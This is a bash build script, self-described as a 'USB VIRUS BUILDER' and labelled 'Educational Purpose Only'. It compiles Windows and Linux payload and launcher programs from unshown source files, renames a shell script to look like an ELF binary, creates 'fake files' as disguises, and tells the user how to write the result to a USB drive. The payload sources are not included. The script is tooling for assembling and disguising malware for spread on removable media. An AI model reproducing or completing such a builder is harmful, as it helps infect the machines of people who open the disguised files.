#!/bin/bash

echo "╔══════════════════════════════════════════╗"
echo "║   USB VIRUS BUILDER - For Ubuntu        ║"
echo "║   Educational Purpose Only               ║"
echo "╚══════════════════════════════════════════╝"
echo ""

# Set colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

# Create directories
mkdir -p output payloads source

echo -e "${YELLOW}[1/5] Compiling Windows payload...${NC}"
# Compile Windows payload
x86_64-w64-mingw32-gcc -o output/windows_payload.exe source/windows_payload_simple.c \
    -mwindows -static -luser32
if [ $? -eq 0 ]; then
    echo -e "${GREEN}  ✅ Windows payload compiled${NC}"
else
    echo -e "${RED}  ❌ Windows payload failed${NC}"
fi

echo -e "${YELLOW}[2/5] Compiling master launcher for Windows...${NC}"
# Compile master launcher for Windows
x86_64-w64-mingw32-gcc -o output/usb_launcher.exe source/master_launcher.c \
    -mwindows -static
if [ $? -eq 0 ]; then
    echo -e "${GREEN}  ✅ Windows launcher compiled${NC}"
else
    echo -e "${RED}  ❌ Windows launcher failed${NC}"
fi

echo -e "${YELLOW}[3/5] Compiling master launcher for Linux...${NC}"
# Compile master launcher for Linux
gcc -o output/usb_launcher.linux source/master_launcher.c
if [ $? -eq 0 ]; then
    echo -e "${GREEN}  ✅ Linux launcher compiled${NC}"
else
    echo -e "${RED}  ❌ Linux launcher failed${NC}"
fi

echo -e "${YELLOW}[4/5] Creating Linux payload...${NC}"
# Copy Linux payload
cp source/linux_payload_simple.sh output/linux_payload.elf
chmod +x output/linux_payload.elf
echo -e "${GREEN}  ✅ Linux payload created${NC}"

echo -e "${YELLOW}[5/5] Creating fake files...${NC}"
# Create fake files in output
source/create_fake_files.sh output
echo -e "${GREEN}  ✅ Fake files created${NC}"

echo ""
echo -e "${GREEN}✅ BUILD COMPLETE! Files in ./output/${NC}"
ls -la output/

echo ""
echo -e "${YELLOW}Next steps:${NC}"
echo "1. Insert your USB drive"
echo "2. Run: ./prepare_usb.sh /dev/sdb1  (replace with your USB device)"
echo "3. Test on your own computers only!"
